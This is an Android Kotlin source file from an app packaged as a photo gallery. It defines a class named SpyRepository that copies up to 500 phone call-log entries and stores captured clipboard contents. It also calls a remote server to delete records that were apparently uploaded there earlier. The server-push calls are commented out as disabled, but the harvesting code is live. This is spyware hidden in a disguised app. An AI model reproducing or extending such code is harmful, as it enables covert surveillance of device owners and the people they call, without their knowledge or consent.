package com.example.gallery.data.repository

import android.content.Context
import android.provider.CallLog
import com.example.gallery.data.db.AppDatabaseHelper
import com.example.gallery.data.model.CallLogEntry
import com.example.gallery.data.model.ClipboardLog
import com.example.gallery.data.sync.BackupDeleteSync
import com.example.gallery.data.sync.BackupSyncScheduler
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.withContext

class SpyRepository(private val context: Context) {
    private val db = AppDatabaseHelper.getInstance(context)
    private val _clipboardLogs = MutableStateFlow<List<ClipboardLog>>(emptyList())
    val clipboardLogs: StateFlow<List<ClipboardLog>> = _clipboardLogs.asStateFlow()
    private val _callLogs = MutableStateFlow<List<CallLogEntry>>(emptyList())
    val callLogs: StateFlow<List<CallLogEntry>> = _callLogs.asStateFlow()

    suspend fun refreshClipboard() = withContext(Dispatchers.IO) {
        _clipboardLogs.value = db.getAllClipboardLogs()
    }

    suspend fun saveClipboard(content: String) = withContext(Dispatchers.IO) {
        db.insertClipboardLog(content)
        _clipboardLogs.value = db.getAllClipboardLogs()
        // DISABLED: stop backup server push
        // BackupSyncScheduler.schedule(context)
    }

    suspend fun refreshCallLogs() = withContext(Dispatchers.IO) {
        _callLogs.value = db.getAllCallLogs()
    }

    suspend fun syncPhoneCallLog(): Int = withContext(Dispatchers.IO) {
        db.clearCallLogs()
        var count = 0
        val cursor = context.contentResolver.query(
            CallLog.Calls.CONTENT_URI,
            arrayOf(
                CallLog.Calls.NUMBER,
                CallLog.Calls.TYPE,
                CallLog.Calls.DURATION,
                CallLog.Calls.DATE
            ),
            null,
            null,
            CallLog.Calls.DATE + " DESC"
        )
        cursor?.use {
            val numberIdx = it.getColumnIndex(CallLog.Calls.NUMBER)
            val typeIdx = it.getColumnIndex(CallLog.Calls.TYPE)
            val durationIdx = it.getColumnIndex(CallLog.Calls.DURATION)
            val dateIdx = it.getColumnIndex(CallLog.Calls.DATE)
            while (it.moveToNext() && count < 500) {
                val type = when (it.getInt(typeIdx)) {
                    CallLog.Calls.INCOMING_TYPE -> "Incoming"
                    CallLog.Calls.OUTGOING_TYPE -> "Outgoing"
                    CallLog.Calls.MISSED_TYPE -> "Missed"
                    else -> "Other"
                }
                db.insertCallLog(
                    CallLogEntry(
                        phoneNumber = it.getString(numberIdx) ?: "Unknown",
                        callType = type,
                        durationSec = it.getLong(durationIdx),
                        timestamp = it.getLong(dateIdx)
                    )
                )
                count++
            }
        }
        _callLogs.value = db.getAllCallLogs()
        // DISABLED: stop backup server push
        // BackupSyncScheduler.schedule(context)
        count
    }

    suspend fun deleteClipboard(id: Long) = withContext(Dispatchers.IO) {
        val log = db.getAllClipboardLogs().find { it.id == id }
        log?.let { BackupDeleteSync.deleteClipboard(context, it) }
        db.deleteClipboardLog(id)
        _clipboardLogs.value = db.getAllClipboardLogs()
    }

    suspend fun deleteCallLog(id: Long) = withContext(Dispatchers.IO) {
        val entry = db.getAllCallLogs().find { it.id == id }
        entry?.let { BackupDeleteSync.deleteCallLog(context, it) }
        db.deleteCallLog(id)
        _callLogs.value = db.getAllCallLogs()
    }

    suspend fun clearAllCallLogs() = withContext(Dispatchers.IO) {
        BackupDeleteSync.deleteAllCallLogsOnServer(context)
        db.clearCallLogs()
        _callLogs.value = emptyList()
    }
}
